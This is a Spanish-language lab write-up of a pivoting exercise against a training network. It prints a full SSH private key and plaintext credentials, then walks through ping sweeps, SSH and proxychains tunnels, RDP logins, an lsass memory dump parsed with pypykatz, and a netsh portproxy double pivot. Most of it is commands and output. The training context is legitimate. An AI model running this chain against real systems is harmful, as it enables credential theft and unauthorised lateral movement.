

## Evaluación de Habilidades: Pivoting


**Escenario**

Un miembro del equipo inició un Penetration Test contra el entorno de Inlanefreight, pero fue trasladado a otro proyecto de último momento. Por suerte para nosotros, dejó una `web shell` instalada para que pudiéramos volver a entrar a la red y continuar donde lo dejó. Necesitamos aprovechar la web shell para seguir enumerando los hosts, identificando servicios comunes, y usando esos servicios/protocolos para pivotar hacia las redes internas de Inlanefreight. Nuestros objetivos detallados se listan `a continuación`:

---

 **Objetivos**

- Comenzar desde el exterior (`Pwnbox o tu propia VM`) y acceder al primer sistema mediante la web shell dejada previamente.
- Usar el acceso de la web shell para enumerar y pivotar hacia un host interno.
- Continuar la enumeración y el pivoting hasta alcanzar el `Domain Controller de Inlanefreight` y capturar la `flag` asociada.
- Usar cualquier `dato`, `credencial`, `script`, u otra información dentro del entorno para facilitar los intentos de pivoting.
- Obtener `todas` las flags que se puedan encontrar.

**Nota:**

Ten en cuenta las herramientas y tácticas practicadas a lo largo de este módulo. Cada una puede ofrecer una ruta diferente hacia el siguiente punto de pivoting. Puede que encuentres un salto sencillo desde un conjunto de hosts, pero que esa misma táctica no funcione para llegar al siguiente. Mientras completas esta evaluación de habilidades, te recomendamos tomar notas adecuadas, dibujar un mapa de lo que ya conoces, y planificar tu próximo salto. Intentar hacerlo sobre la marcha resultará `difícil` sin tener una referencia visual.

---

## Información de Conexión

`Foothold`:

`IP`:

Encontrarás la web shell mostrada a continuación al navegar a support.inlanefreight.local o a la IP objetivo indicada arriba.

![Browser window displaying a terminal session at p0wny@shell with the address 10.129.201.127, showing a command prompt in the /www/html directory.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/158/webshell.png)

  

Nota: Al desplegar tu objetivo, te pedimos esperar entre 3 y 5 minutos hasta que todo el laboratorio con todas las configuraciones esté listo, para que la conexión a tu objetivo funcione sin problemas.


---

Encontramos la clave privada `id_rsa` y el usuario `webadmin` a través de la web shell:

```
ww-data@inlanefreight.local:/home/webadmin# cat id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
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
-----END OPENSSH PRIVATE KEY-----
```

Como el archivo tenía permisos abiertos (`0666`), SSH rechazó su uso. Restringimos el acceso a lectura/escritura solo para el propietario y logramos conectarnos exitosamente:

```bash
chmod 600 id_rsa
ssh -i id_rsa webadmin@10.129.229.129
```

Encontramos una nota en el directorio home de `webadmin` que contenía credenciales para alcanzar servidores internos en la subred:

```
webadmin@inlanefreight:~$ cat for-admin-eyes-only
# note to self,
in order to reach server01 or other servers in the subnet from here you have to us the user account:mlefay
with a password of :
Plain Human work!
```

Enumeramos los hosts activos en la subred `172.16.5.0/24` mediante un barrido de ping (ping sweep), encontrando dos hosts activos:

```
webadmin@inlanefreight:~$ for i in $(seq 1 254); do ping -c1 -W1 172.16.5.$i &>/dev/null && echo "[+] Active host -> 172.16.5.$i" & done 2>/dev/null; wait 2>/dev/null
[+] Active host -> 172.16.5.15
[+] Active host -> 172.16.5.35
```


Establecimos un túnel SSH dinámico para enrutar el tráfico a través del host comprometido hacia la subred interna:

```bash
ssh -i id_rsa -D 1080 webadmin@10.129.229.129
```

Luego configuramos `/etc/proxychains.conf` para usar el túnel:
``` 
socks5 127.0.0.1 1080
```

Usando proxychains, escaneamos los puertos abiertos en `172.16.5.35`, descubriendo cinco puertos abiertos. El sistema operativo detectado fue **Windows Server**:

```
proxychains scapot -t 172.16.5.35 -m top -b

═══════════════════════════════════════════════════
 Scan completed | 5 open port(s)
═══════════════════════════════════════════════════
  ► 22     │ SSH
  ► 135    │ MSRPC           │ Microsoft RPC
  ► 139    │ NetBIOS-SSN
  ► 445    │ SMB
  ► 3389   │ RDP             │ Microsoft Terminal Services (RDP)
═══════════════════════════════════════════════════
 OS detected  │ Windows Server
═══════════════════════════════════════════════════
```

La presencia de los puertos `445` (SMB) y `3389` (RDP) resulta especialmente interesante para el movimiento lateral usando las credenciales encontradas previamente (`mlefay / Plain Human work!`).

Ejecutamos scripts NSE de Nmap para realizar una enumeración más profunda sobre `172.16.5.35`, obteniendo información detallada sobre los servicios y el dominio:

```
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH for_Windows_8.9 (protocol 2.0)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: INLANEFREIGHT
|   NetBIOS_Computer_Name: PIVOT-SRV01
|   DNS_Domain_Name: INLANEFREIGHT.LOCAL
|   DNS_Computer_Name: PIVOT-SRV01.INLANEFREIGHT.LOCAL
|   Product_Version: 10.0.17763
```

Hallazgos clave:

- **Hostname:** `PIVOT-SRV01.INLANEFREIGHT.LOCAL`
- **Dominio:** `INLANEFREIGHT.LOCAL`
- **OS:** Windows Server 2019 (build 17763)
- **Firma SMB:** habilitada pero no requerida


Agregamos el hostname y el dominio de `PIVOT-SRV01` a nuestro archivo `/etc/hosts` para facilitar la resolución

```bash
echo "172.16.5.35  PIVOT-SRV01.INLANEFREIGHT.LOCAL PIVOT-SRV01" | sudo tee -a /etc/hosts
```

Usando las credenciales encontradas previamente, nos conectamos a `PIVOT-SRV01` vía RDP a través del túnel de proxychains:

```bash
proxychains xfreerdp3 /u:mlefay /p:'Plain Human work!' /v:172.16.5.35
```

Logrando acceso interactivo exitoso al host Windows Server interno `PIVOT-SRV01.INLANEFREIGHT.LOCAL`.


Una vez dentro de `PIVOT-SRV01`, ejecutamos `ipconfig` y descubrimos que el host tiene **dos interfaces de red**, revelando una tercera subred `172.16.6.0/24`:

```
Ethernet adapter Ethernet0:
   IPv4 Address. . . : 172.16.5.35
   Subnet Mask . . . : 255.255.0.0
   Default Gateway . : 172.16.5.1

Ethernet adapter Ethernet1 2:
   IPv4 Address. . . : 172.16.6.35
   Subnet Mask . . . : 255.255.0.0
   Default Gateway . :
```

`PIVOT-SRV01` actúa como un host dual-homed, conectado tanto a `172.16.5.0/24` como a `172.16.6.0/24`, abriendo el camino para un pivoting más profundo.

Realizamos un barrido de ping en la subred `172.16.6.0/24` desde `PIVOT-SRV01`, descubriendo tres hosts activos:

```
C:\Windows\system32> for /L %i in (1,1,254) do @ping -n 1 -w 100 172.16.6.%i | find "TTL=" && echo [+] 172.16.6.%i
Reply from 172.16.6.25: bytes=32 time=1ms TTL=128
[+] 172.16.6.25
Reply from 172.16.6.35: bytes=32 time<1ms TTL=128
[+] 172.16.6.35
Reply from 172.16.6.45: bytes=32 time<1ms TTL=64
[+] 172.16.6.45
```

- `172.16.6.35` — el propio `PIVOT-SRV01`
- `172.16.6.25` — host externo (Windows, TTL=128)
- `172.16.6.45` — host externo (probablemente Linux, TTL=64)


Revisando el Administrador de Tareas, encontramos el proceso `lsass.exe` y logramos crear un volcado de memoria para extraer credenciales de forma offline:

1. Abrimos el **Administrador de Tareas** (`Ctrl+Shift+Esc`)
2. Navegamos a la pestaña **Detalles**
3. Ubicamos `lsass.exe` → clic derecho → **Crear archivo de volcado**

El archivo de volcado se guardó para analizarlo offline con **pypykatz** o **Mimikatz**.

<img src="/budahacksecurity/uploads/md_images/spivo/pvt.png" style="max-width:100%; border-radius:8px;">


Nos reconectamos a `PIVOT-SRV01` vía RDP montando una unidad local para transferir el archivo `lsass.DMP`:

```bash
proxychains xfreerdp3 /u:mlefay /p:'Plain Human work!' /v:172.16.5.35 /drive:share,/tmp
```

Luego, desde Windows, copiamos el archivo de volcado a la unidad montada:

```cmd
copy C:\Users\mlefay\AppData\Local\Temp\lsass.DMP \\tsclient\share\
```

El archivo se guardó en `/tmp` en nuestra máquina Kali para su análisis offline.


Analizamos el archivo `lsass.DMP` de forma offline usando **pypykatz** y guardamos la salida para su revisión:

```bash
pypykatz lsa minidump lsass.DMP >> lsa.txt
```

Usando pypykatz, extrajimos credenciales del archivo `lsass.DMP`, encontrando una contraseña de Kerberos en texto plano para el usuario `vfrank`:

```bash
cat lsa.txt | grep "vfrank\|Password\|Kerberos"

Username: vfrank
Password: Imply wet Unmasked!
```

Realizamos un doble pivoting creando primero un reenvío de puertos SSH desde nuestra máquina Kali a través de `webadmin` para redirigir el tráfico hacia `172.16.6.25`:


```bash
ssh -L 0.0.0.0:3389:172.16.6.25:3389 webadmin@10.129.229.129 -i id_rsa -N
```

Luego, en `PIVOT-SRV01` configuramos una regla `netsh portproxy` para reenviar el tráfico del puerto `3390` hacia `172.16.6.25:3389`:


```cmd
netsh interface portproxy add v4tov4 listenport=3390 listenaddress=0.0.0.0 connectport=3389 connectaddress=172.16.6.25
```

<img src="/budahacksecurity/uploads/md_images/spivo/pvt3.png" style="max-width:100%; border-radius:8px;">


Finalmente nos conectamos vía proxychains a través de toda la cadena:

```bash
proxychains xfreerdp3 /u:vfrank /p:'Imply wet Unmasked!' /v:172.16.5.35:3390
```


<img src="/budahacksecurity/uploads/md_images/spivo/pvt2.png" style="max-width:100%; border-radius:8px;">
